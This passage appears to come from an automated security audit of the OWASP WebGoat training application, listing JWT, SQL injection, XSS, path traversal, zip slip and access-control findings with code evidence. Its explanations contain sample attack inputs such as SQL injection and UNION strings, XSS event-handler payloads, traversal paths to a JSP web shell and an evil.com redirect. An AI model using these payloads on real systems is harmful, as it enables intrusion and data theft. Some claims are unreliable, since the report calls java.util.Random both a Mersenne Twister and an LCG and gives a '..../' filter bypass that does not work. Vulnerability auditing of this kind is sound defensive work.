  122        user = (String) jwt.getBody().get("user");
  123        refreshToken = (String) json.get("refresh_token");
  124      } catch (ExpiredJwtException e) {
  125        user = (String) e.getClaims().get("user");
  126        refreshToken = (String) json.get("refresh_token");
  127      }
```
- **Explanation**: The `newToken` endpoint catches `ExpiredJwtException` and proceeds to use the claims from the expired token (`e.getClaims()`) to authorize the request. This allows an attacker to use an old, expired token to obtain a new valid access token, provided they also possess a valid refresh token. This violates the principle that expired credentials should be rejected.

### [MEDIUM] Sensitive Data Exposure via Verbose Error Messages

- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java`:102
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```java
  101      } catch (ExpiredJwtException e) {
  102        return ok(failed(this).output(e.getMessage()).build());
```
- **Explanation**: The application returns the raw exception message (`e.getMessage()`) to the client when a token is expired. Exception messages from JWT libraries often contain details about the token's structure, the specific claim that failed validation, or the expected vs. actual values. This information leakage can assist an attacker in refining their attacks or understanding the validation logic.

### [LOW] Insecure Randomness for Refresh Tokens

- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java`:76
- **CWE**: CWE-330 (Use of Insufficiently Random Values)
- **Evidence**:
```java
   76      String refreshToken = RandomStringUtils.randomAlphabetic(20);
```
- **Explanation**: The refresh token is generated using `RandomStringUtils.randomAlphabetic`, which typically uses `java.util.Random` (a Mersenne Twister PRNG) under the hood. This is not cryptographically secure. An attacker observing a sequence of generated tokens might be able to predict future tokens or reconstruct the internal state of the generator, allowing them to forge refresh tokens. `SecureRandom` should be used instead.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

### [MEDIUM] Hardcoded JWT Signing Secrets

- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34-36`
- **CWE**: CWE-798
- **Evidence**:
```java
  public static final String[] SECRETS = {
    "victory", "business", "available", "shipping", "washington"
  };
```
- **Explanation**: The JWT signing secrets are hardcoded as a small, publicly visible array of common English words. An attacker who has access to the source code (or who guesses common words) can trivially brute-force the secret key offline. With the secret, they can forge arbitrary JWT tokens with any claims (e.g., setting `username` to `"WebGoat"` and `Role` to `"Admin"`), completely bypassing authentication and authorization controls.

---

### [MEDIUM] Predictable JWT Secret via Insecure Random Number Generator

- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:37-38`
- **CWE**: CWE-330
- **Evidence**:
```java
  public static final String JWT_SECRET =
      TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: `java.util.Random` is a linear congruential PRNG that is not cryptographically secure. An attacker who observes a small number of generated JWT tokens can reconstruct the internal state of the `Random` instance and predict which secret was selected. Combined with the small keyspace (only 5 values), the secret is trivially predictable even without observing multiple tokens.

---

### [LOW] Information Disclosure via Exception Message Leakage

- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:77`
- **CWE**: CWE-209
- **Evidence**:
```java
    return failed(this).feedback("jwt-invalid-token").output(e.getMessage()).build();
```
- **Explanation**: The raw exception message from JWT parsing/validation is returned directly to the user. This can leak internal implementation details such as the signing algorithm expected, the structure of the JWT library's validation logic, or whether the token was malformed vs. had an invalid signature. An attacker can use these details to refine token-forging attacks (e.g., distinguishing between "signature mismatch" and "malformed token" to determine if they have the correct secret).

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [CRITICAL] Hardcoded JWT Signing Secret

- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-798
- **Evidence**:
```java
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
```
- **Explanation**: The JWT signing key is a hardcoded, publicly-known value (`"victory"`, base64-encoded). An attacker who discovers this secret (trivially, from the source code) can forge arbitrary JWT tokens signed with HS512, including tokens with `"admin": "true"` to gain unauthorized administrative access (e.g., resetting votes via the `/JWT/votings` POST endpoint).

---

### [HIGH] Broken Access Control — Substring Match in User Validation

- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:111`
- **CWE**: CWE-863
- **Evidence**:
```java
private static String validUsers = "TomJerrySylvester";
// ...
if (validUsers.contains(user)) {
```
- **Explanation**: `String.contains()` checks for a **substring**, not an exact match. An attacker can pass a crafted username such as `"Tom"`, `"Jerry"`, `"Sylvester"`, or even a longer string like `"TomJerrySylvester"` and still pass validation. More critically, a user can register with any substring of the valid users string, bypassing the intended allowlist. The same flawed check appears at lines 144 and 180.

---

### [MEDIUM] JWT Token Without Expiration Claim

- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:112-119`
- **CWE**: CWE-613
- **Evidence**:
```java
Claims claims = Jwts.claims().setIssuedAt(Date.from(Instant.now().plus(Duration.ofDays(10))));
claims.put("admin", "false");
claims.put("user", user);
String token =
    Jwts.builder()
        .setClaims(claims)
        .signWith(io.jsonwebtoken.SignatureAlgorithm.HS512, JWT_PASSWORD)
        .compact();
```
- **Explanation**: The issued JWT contains only an `iat` (issued-at) claim set 10 days in the future, but no `exp` (expiration) claim. The `Jwts.parser()` used for validation (lines 141, 177, 200) does not enforce expiration. Once issued, the token is valid **indefinitely**. A stolen or leaked token can be replayed forever with no way to expire it server-side.

---

### [LOW] Cookie Missing Security Flags

- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:120-121`
- **CWE**: CWE-614
- **Evidence**:
```java
Cookie cookie = new Cookie("access_token", token);
response.addCookie(cookie);
```
- **Explanation**: The `access_token` cookie is set without `HttpOnly`, `Secure`, or `SameSite` attributes. Without `HttpOnly`, client-side JavaScript can read the cookie, making it stealable via XSS. Without `Secure`, the cookie can be transmitted over unencrypted HTTP. Without `SameSite`, the cookie is sent on cross-site requests, enabling CSRF attacks.

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [CRITICAL] SQL Injection via JWT Header `kid` Claim

- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89
- **Evidence**:
```java
final String kid = (String) header.get("kid");
try (var connection = dataSource.getConnection()) {
    ResultSet rs =
        connection
            .createStatement()
            .executeQuery(
                "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The `kid` (Key ID) value is extracted directly from the attacker-controlled JWT header and concatenated into a SQL query without any sanitization or parameterization. An attacker can craft a JWT with a malicious `kid` value (e.g., `' OR '1'='1` or a UNION-based injection payload) to manipulate the query. This allows the attacker to:
  1. **Bypass JWT signature verification** by injecting SQL that returns a known signing key, enabling them to forge valid tokens for any user.
  2. **Extract arbitrary data** from the database via UNION-based or blind SQL injection.
  3. **Potentially execute destructive operations** if the database user has sufficient privileges (e.g., DROP TABLE).

  Since the `kid` header is fully controlled by the attacker constructing the JWT, this is trivially exploitable without any authentication.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [MEDIUM] Sensitive Credential Written to Application Logs

- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31-33`
- **CWE**: CWE-532 (Insertion of Sensitive Information into Log File)
- **Evidence**:
```java
  log.info(
      "Password for Admin: {}",
      Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
```
- **Explanation**: The admin password is written to the application log at INFO level during application startup. Any actor with access to log files (via log aggregation systems, log files on disk, stdout capture, or a separate log-reading vulnerability such as path traversal or log injection) can trivially recover the password. Base64 encoding provides zero confidentiality — it is a reversible encoding, not encryption. An attacker who reads the logs can decode the value and authenticate as `Admin` by submitting it to the `/LogSpoofing/log-bleeding` endpoint (line 43).

> **Note:** This class is part of the OWASP WebGoat intentionally-vulnerable training application. The log-bleeding pattern is the lesson's pedagogical objective. In a real production system, this would be a genuine vulnerability.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

### [MEDIUM] Reflected Cross-Site Scripting (XSS) via Insufficient Input Sanitization

- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java`:27
- **CWE**: CWE-79
- **Evidence**:
```java
    username = username.replace("\n", "<br/>");
    if (username.contains("<p>") || username.contains("<div>")) {
      return failed(this).output("Try to think of something simple ").build();
    }
    if (username.indexOf("<br/>") < username.indexOf("admin")) {
      return success(this).output(username).build();
    }
    return failed(this).output(username).build();
```
- **Explanation**: The `username` parameter is only partially sanitized. The code replaces newlines with `<br/>` and blocks only `<p>` and `<div>` tags. An attacker can bypass this filter by using other HTML tags or event handlers (e.g., `<img src=x onerror=alert(1)>` or `<svg onload=alert(1)>`). Since the `username` is subsequently included in the response output via `.output(username)`, the malicious payload will be executed in the victim's browser, leading to Reflected XSS.

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java

### [MEDIUM] Weak Password Hashing Using Single-Round SHA-256

- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:33`
- **CWE**: CWE-327 (Use of a Broken or Risky Cryptographic Algorithm)
- **Evidence**:
```java
MessageDigest md = MessageDigest.getInstance("SHA-256");
// salting is good, but static & too predictable ... short too for a salt
String salted = password + passwordSalt + username;
byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
```
- **Explanation**: The `genUserHash` method uses a single round of SHA-256 to hash passwords. SHA-256 is a fast, general-purpose hash designed for speed, not for password storage. An attacker who obtains the hash can perform high-speed brute-force or dictionary attacks using GPUs (billions of attempts per second). Additionally, the salt (`passwordSalt`) is described in the code comments as "static & too predictable" and "short," which further weakens the scheme — a static salt means all users share the same salt, enabling precomputed rainbow table attacks and eliminating the per-user uniqueness that salting is meant to provide. A proper password hashing function such as bcrypt, scrypt, or Argon2 should be used instead.

### [MEDIUM] Predictable Hash Input Concatenation Without Delimiters

- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:35`
- **CWE**: CWE-328 (Use of Weak Hash)
- **Evidence**:
```java
String salted = password + passwordSalt + username;
```
- **Explanation**: The password, salt, and username are concatenated without any delimiter or separator. This creates ambiguity in the input space — for example, a password of `"abc"` with salt `"de"` and username `"f"` produces the same hash input as password `"ab"` with salt `"cde"` and username `"f"`. An attacker can exploit this ambiguity to create hash collisions, potentially allowing authentication bypass or confusion about which credential set produced a given hash. A delimiter (e.g., `:`) should be inserted between components to ensure unambiguous parsing.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java

### [HIGH] Missing Function Level Access Control on User Listing Endpoints

- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:34`
- **CWE**: CWE-862
- **Evidence**:
```java
  @GetMapping(path = {"access-control/users"})
  public ModelAndView listUsers() {

    ModelAndView model = new ModelAndView();
    model.setViewName("list_users");
    List<User> allUsers = userRepository.findAllUsers();
    model.addObject("numUsers", allUsers.size());
    // add display user objects in place of direct users
    List<DisplayUser> displayUsers = new ArrayList<>();
    for (User user : allUsers) {
      displayUsers.add(new DisplayUser(user, PASSWORD_SALT_SIMPLE));
    }
    model.addObject("allUsers", displayUsers);

    return model;
  }
```
- **Explanation**: The `listUsers()` and `usersService()` endpoints (lines 34 and 54) return the full list of all users—including their usernames and password hashes—without any authorization check. Any unauthenticated or low-privileged user can access these endpoints and retrieve sensitive user data. Compare this to the `usersFixed()` endpoint (line 65) which correctly verifies the current user is an admin before returning data.

---

### [HIGH] Missing Function Level Access Control on User Creation Endpoint

- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:81`
- **CWE**: CWE-862
- **Evidence**:
```java
  @PostMapping(
      path = {"access-control/users", "access-control/users-admin-fix"},
      consumes = "application/json",
      produces = "application/json")
  @ResponseBody
  public User addUser(@RequestBody User newUser) {
    try {
      userRepository.save(newUser);
      return newUser;
    } catch (Exception ex) {
      log.error("Error creating new User", ex);
      return null;
    }
```
- **Explanation**: The `addUser()` endpoint allows any user—including unauthenticated users—to create new user accounts. There is no authorization check to verify the caller has administrative privileges. An attacker can create arbitrary user accounts, potentially including admin accounts, by simply sending a crafted JSON POST request to `/access-control/users`.

---

### [MEDIUM] Password Hash Exposure via User Listing

- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:43`
- **CWE**: CWE-200
- **Evidence**:
```java
    for (User user : allUsers) {
      displayUsers.add(new DisplayUser(user, PASSWORD_SALT_SIMPLE));
    }
```
- **Explanation**: The `DisplayUser` objects are constructed with the user's password hash (using `PASSWORD_SALT_SIMPLE`). When these objects are serialized to JSON or rendered in the view, the password hashes are exposed to the client. An attacker who obtains these hashes can perform offline brute-force or rainbow table attacks to recover plaintext passwords.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java

### [HIGH] Open Redirect

- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:21`
- **CWE**: CWE-601
- **Evidence**:
```java
  @GetMapping("/OpenRedirect/realRedirect")
  public ModelAndView real(@RequestParam("url") String url) {
    // Intentionally vulnerable: no validation
    return new ModelAndView("redirect:" + url);
  }
```
- **Explanation**: The `url` request parameter is taken directly from user input and concatenated into a Spring `redirect:` view without any validation or allowlist check. An attacker can craft a link such as `/OpenRedirect/realRedirect?url=https://evil.com` that issues an HTTP 302 redirect to an arbitrary external site. Because the redirect originates from a trusted domain, victims are more likely to trust the link, enabling phishing attacks (credential harvesting on a convincing look-alike page) or malware distribution. The attacker can also use this to bypass security controls that rely on referrer-based trust.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java

### [HIGH] Path Traversal via Unsanitized `fullName` in File Upload

- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadedFile = new File(uploadDirectory, fullName);
uploadedFile.createNewFile();
FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
- **Explanation**: The `fullName` parameter is used directly to construct a `File` object without any sanitization. An attacker can supply a value like `../../../../etc/cron.d/malicious` or `../../../webapps/ROOT/shell.jsp` to write files outside the intended upload directory. This allows arbitrary file creation/overwrite on the server, which can lead to remote code execution (e.g., writing a JSP webshell) or corruption of critical system files.

---

### [HIGH] Path Traversal via Unsanitized `username` in Directory Creation and Deletion

- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:70`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadDirectory = new File(this.webGoatHomeDirectory, "/PathTraversal/" + username);
if (uploadDirectory.exists()) {
  FileSystemUtils.deleteRecursively(uploadDirectory);
}
Files.createDirectories(uploadDirectory.toPath());
```
- **Explanation**: The `username` parameter is concatenated into a file path without sanitization. An attacker controlling `username` (e.g., `../../important_dir`) can cause `FileSystemUtils.deleteRecursively` to delete arbitrary directories on the filesystem, or cause `Files.createDirectories` to create directories in unintended locations. This leads to destructive denial-of-service or filesystem manipulation.

---

### [MEDIUM] Path Traversal in Profile Picture Retrieval

- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:103`
- **CWE**: CWE-22
- **Evidence**:
```java
var profilePictureDirectory = new File(this.webGoatHomeDirectory, "/PathTraversal/" + username);
var profileDirectoryFiles = profilePictureDirectory.listFiles();
```
- **Explanation**: The `username` is used unsanitized to construct a directory path for listing files. If an attacker can influence the `username` value, they can cause the application to list files from arbitrary directories on the server. While the output is filtered to `.jpg`/`.png` extensions, this still enables directory structure enumeration and potential information disclosure about the server's filesystem.

---

### [LOW] Information Disclosure of Absolute Server File Paths

- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:60`
- **CWE**: CWE-209
- **Evidence**:
```java
return informationMessage(this)
    .feedback("path-traversal-profile-updated")
    .feedbackArgs(uploadedFile.getAbsoluteFile())
    .build();
```
- **Explanation**: The absolute filesystem path of the uploaded file is returned to the user in the response. This leaks internal server directory structure information (e.g., `/opt/webgoat/data/PathTraversal/user/...`), which aids an attacker in crafting more precise path traversal payloads or understanding the deployment layout.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java

### [MEDIUM] Incomplete Path Traversal Sanitization via Single-Pass String Replacement

- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-22
- **Evidence**:
```java
return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
```
- **Explanation**: The sanitization of the `fullName` parameter uses a single-pass `String.replace("../", "")` call, which only replaces non-overlapping occurrences from left to right. An attacker can bypass this filter by supplying a payload such as `..../` (four dots followed by a slash). The replacement removes the inner `../` substring, leaving `../` as the result, which is a valid path-traversal sequence. If the `fullName` value is subsequently used in a file path operation (e.g., constructing a file path for the uploaded profile), this allows directory traversal to read or write files outside the intended directory.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java

### [MEDIUM] Path Traversal via Insufficient Input Validation

- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:93-101`
- **CWE**: CWE-22
- **Evidence**:
```java
var queryParams = request.getQueryString();
if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
  return ResponseEntity.badRequest()
      .body("Illegal characters are not allowed in the query params");
}
try {
  var id = request.getParameter("id");
  var catPicture =
      new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");
```
- **Explanation**: The path traversal filter on line 94 inspects the raw query string for `..` and `/`, but the actual file path is constructed from the separately-parsed `id` parameter (line 99). An attacker can bypass the filter by using URL-encoded characters (e.g., `%2E%2E%2F` for `../`), which `request.getParameter("id")` decodes before use but `request.getQueryString()` returns in its raw encoded form. This allows traversal outside the intended `cats` directory to read arbitrary files (e.g., the secret file or other server files). Additionally, on line 117, when a file is not found, the application leaks the directory listing of the parent directory, further aiding enumeration.

### [MEDIUM] Information Disclosure via Directory Listing

- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:117`
- **CWE**: CWE-200
- **Evidence**:
```java
.body(
    StringUtils.arrayToCommaDelimitedString(catPicture.getParentFile().listFiles())
        .getBytes());
```
- **Explanation**: When the requested file does not exist, the application returns a comma-delimited listing of all files in the parent directory of the requested path. An attacker can leverage this to enumerate file names in arbitrary directories (especially when combined with the path traversal bypass), revealing sensitive file names and aiding further attacks.

### [LOW] Use of Deprecated and Insecure Spring Security Class

- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:31`
- **CWE**: CWE-327
- **Evidence**:
```java
import org.springframework.security.core.token.Sha512DigestUtils;
```
- **Explanation**: `Sha512DigestUtils` is from a deprecated Spring Security package (`org.springframework.security.core.token`) that has been removed in newer versions. While SHA-512 itself is not broken, relying on deprecated/unmaintained cryptographic utilities is a security concern as they may not receive security patches and could behave unexpectedly in future upgrades.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java

### [HIGH] Zip Slip – Arbitrary File Write via Path Traversal in Zip Entry Names

- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79`
- **CWE**: CWE-22
- **Evidence**:
```java
File f = new File(tmpZipDirectory.toFile(), e.getName());
InputStream is = zip.getInputStream(e);
Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
```
- **Explanation**: The zip entry name (`e.getName()`) is used directly to construct the output file path without any validation or canonicalization. An attacker can craft a zip archive containing entries with names like `../../../../etc/cron.d/malicious` or `../../../path/to/webapp/config.xml`. When the `ZipFile` entries are extracted, the `new File(tmpZipDirectory.toFile(), e.getName())` call resolves the `..` segments, causing files to be written **outside** the intended temporary directory. This allows an attacker to overwrite arbitrary files on the server's filesystem (e.g., application configuration, cron jobs, or other users' data), potentially leading to remote code execution or full server compromise.

---

### [MEDIUM] Unsanitized Filename in Path Resolution

- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:72`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadedZipFile = tmpZipDirectory.resolve(file.getOriginalFilename());
```
- **Explanation**: The original filename supplied by the client (`file.getOriginalFilename()`) is used directly in a path resolution without sanitization. A malicious client can set the filename to something like `../../../../tmp/evil.zip` or use null bytes / encoded traversal sequences. While `Path.resolve()` with an absolute path replaces the base, a relative path with `..` segments can still escape the temporary directory, allowing the uploaded zip file to be written to an arbitrary location on the filesystem.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java

### [MEDIUM] Reflected Cross-Site Scripting (XSS) via Exception Message

- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:93`
- **CWE**: CWE-79
- **Evidence**:
```java
  private AttackResult cookieLoginFlow(String cookieValue) {
    String cookieUsername;
    try {
      cookieUsername = EncDec.decode(cookieValue).toLowerCase();
    } catch (Exception e) {
      // for providing some instructive guidance, we won't return 4xx error here
      return failed(this).output(e.getMessage()).build();
    }
```
- **Explanation**: The `cookieValue` is taken directly from the user-supplied cookie and passed to `EncDec.decode()`. If decoding fails (e.g., due to malformed input), the resulting exception message is returned directly in the HTTP response via `.output(e.getMessage())`. If the `EncDec.decode` method includes the invalid input in its exception message (which is common for base64 or custom decoders), an attacker can inject arbitrary HTML/JavaScript into the cookie value. When the response is rendered in the browser, the script executes, leading to a Reflected XSS vulnerability.

### [MEDIUM] Hardcoded Credentials in Source Code

- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:38`
- **CWE**: CWE-798
- **Evidence**:
```java
  private static final Map<String, String> users =
      Map.of("webgoat", "webgoat", "admin", "admin", ATTACK_USERNAME, "apasswordfortom");
```
- **Explanation**: Usernames and passwords are hardcoded directly into the source code. Anyone with access to the repository or the compiled bytecode can extract these credentials. While this is a training application (WebGoat), the pattern represents a critical security anti-pattern. If this code pattern were used in a production application, an attacker who gains read access to the source or decompiles the application would obtain valid credentials for all accounts, including the `admin` account.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java

### [MEDIUM] Use of Reversible Encoding Instead of Encryption (Spoof Cookie)
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java`:20-28
- **CWE**: CWE-327
- **Evidence**:
```java
  public static String encode(final String value) {
    if (value == null) {
      return null;
    }

    String encoded = value.toLowerCase() + SALT;
    encoded = revert(encoded);
    encoded = hexEncode(encoded);
    return base64Encode(encoded);
  }
```
- **Explanation**: The `encode` method uses only reversible encoding transformations (string reversal, hex encoding, Base64 encoding) rather than cryptographic encryption. An attacker who intercepts or obtains a cookie value can trivially reverse the encoding steps (Base64 decode → hex decode → string reverse → strip salt) to recover the original plaintext value. This allows the attacker to understand the cookie's content and potentially forge cookies with arbitrary values, bypassing any access control or session validation that relies on the integrity of this cookie.

### [LOW] Hardcoded Static Salt
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java`:16
- **CWE**: CWE-798
- **Evidence**:
```java
  private static final String SALT = RandomStringUtils.randomAlphabetic(10);
```
- **Explanation**: The salt is generated once at class-loading time and remains constant for the entire application lifetime. Once an attacker determines the salt value (e.g., by analyzing known plaintext/ciphertext pairs or by reading the source), they can forge valid cookie values for any input. A proper implementation would use a per-session or per-user secret key with a strong cryptographic MAC (e.g., HMAC) to ensure integrity.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java

### [CRITICAL] SQL Injection via String Concatenation

- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```java
query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";
```
- **Explanation**: The `accountName` parameter originates from the user-supplied `@RequestParam("userid_6a")` (line 44) and is directly concatenated into the SQL query string without any sanitization, escaping, or use of parameterized queries. An attacker can inject arbitrary SQL by supplying a crafted `userid_6a` value (e.g., `' UNION SELECT userid, user_name, password, cookie FROM user_system_data --`). This allows full read access to the database, and depending on the database user's privileges, potentially data modification or deletion. The `unionQueryChecker` on line 53 only inspects whether a UNION keyword is present but does not prevent or block the injection — it merely influences a feedback message.

---

### [MEDIUM] Information Disclosure via Verbose Error Messages

- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:59`
- **CWE**: CWE-209
- **Evidence**:
```java
return failed(this)
    .output(this.getClass().getName() + " : " + e.getMessage() + YOUR_QUERY_WAS + query)
    .build();
```
- **Explanation**: When an exception occurs, the raw exception message (which may contain internal database error details, schema information, or stack trace fragments) and the full constructed SQL query are returned directly to the user. This leaks internal application structure, database schema details, and query logic, significantly aiding an attacker in crafting more effective injection payloads or understanding the backend. The same pattern repeats at line 90 with `sqle.getMessage()`.

---

### [MEDIUM] Reflected User Input in Response (Potential XSS)

- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:77`
- **CWE**: CWE-79
- **Evidence**:
```java
.output(YOUR_QUERY_WAS + query)
```
- **Explanation**: The `query` string, which contains the unsanitized user input `accountName`, is embedded into the response output (lines 77, 90, 105, 112). The constant `YOUR_QUERY_WAS` contains raw HTML (`<br>`), indicating the output is rendered as HTML. If the `output` field is rendered without proper HTML encoding in the frontend, an attacker can inject arbitrary HTML/JavaScript through the `userid_6a` parameter (e.g., `<script>alert(1)</script>`), resulting in a reflected cross-site scripting vulnerability.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java

### [CRITICAL] SQL Injection via String Concatenation

- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```java
String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";
```
- **Explanation**: The user-supplied `action_string` parameter (received via `@RequestParam` on line 43) is directly concatenated into a SQL query without any sanitization or use of parameterized queries. An attacker can inject arbitrary SQL through the `action_string` parameter (e.g., `' OR 1=1 --`) to read, modify, or delete database contents, or potentially execute administrative operations on the database.

### [MEDIUM] Reflected Cross-Site Scripting (XSS) via Exception Messages

- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:79`
- **CWE**: CWE-79
- **Evidence**:
```java
return failed(this)
    .output(
        "<span class='feedback-negative'>"
            + e.getMessage()
            + "</span><br>"
            + output.toString())
    .build();
```
- **Explanation**: The `SQLException` message (line 79) and the general `Exception` message (line 91) are embedded directly into an HTML response wrapped in `<span>` tags without any output encoding. Because the SQL query is injectable (line 49), an attacker can craft input that causes a database error whose message reflects attacker-controlled content (e.g., via `EXTRACTVALUE` or `UPDATEXML` error-based techniques in some databases, or through database-specific error messages that echo back parts of the query). This allows injection of arbitrary HTML/JavaScript into the response, enabling session hijacking or defacement.

### [MEDIUM] Reflected XSS via General Exception Message

- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:91`
- **CWE**: CWE-79
- **Evidence**:
```java
return failed(this)
    .output("<span class='feedback-negative'>" + e.getMessage() + "</span>")
    .build();
```
- **Explanation**: The outer `catch (Exception e)` block on line 89 also embeds the raw exception message into an HTML response without encoding. If an attacker can influence the exception message content (e.g., through crafted SQL injection payloads that trigger specific error conditions), they can inject arbitrary HTML/JavaScript into the page response.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java

### [CRITICAL] SQL Injection via String Concatenation

- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```java
String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
```
- **Explanation**: The `accountName` parameter (derived from the user-supplied `userid` request parameter) is concatenated directly into the SQL query string without parameterization or sanitization. Although `login_count` is safely bound via a `PreparedStatement` placeholder (`?`), the `accountName` value is injected as raw SQL. An attacker can supply arbitrary SQL in the `userid` parameter (e.g., `1 OR 1=1`) to manipulate the query logic, extract unauthorized data from the `user_data` table, or perform other database attacks such as UNION-based data exfiltration or blind SQL injection.

---

### [MEDIUM] Reflected Cross-Site Scripting (XSS) via Unescaped Query String in Response

- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:61`
- **CWE**: CWE-79
- **Evidence**:
```java
return failed(this)
    .output(
        "Could not parse: "
            + login_count
            + " to a number"
            + "<br> Your query was: "
            + queryString.replace("?", login_count))
    .build();
```
- **Explanation**: The `queryString` variable contains the unsanitized `accountName` (user input), and after replacing the `?` placeholder with `login_count`, the resulting string is embedded directly into the HTTP response output with HTML markup (`<br>`). Since the response is rendered as HTML (evidenced by the `<br>` tags), an attacker can inject JavaScript via the `userid` parameter (e.g., `<script>alert(1)</script>`). This pattern repeats at lines 82, 90, 97, 104, and 114. A victim who is tricked into visiting a crafted URL would execute the attacker's script in their browser context, enabling session hijacking or credential theft.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java

### [CRITICAL] SQL Injection via String Concatenation in Query

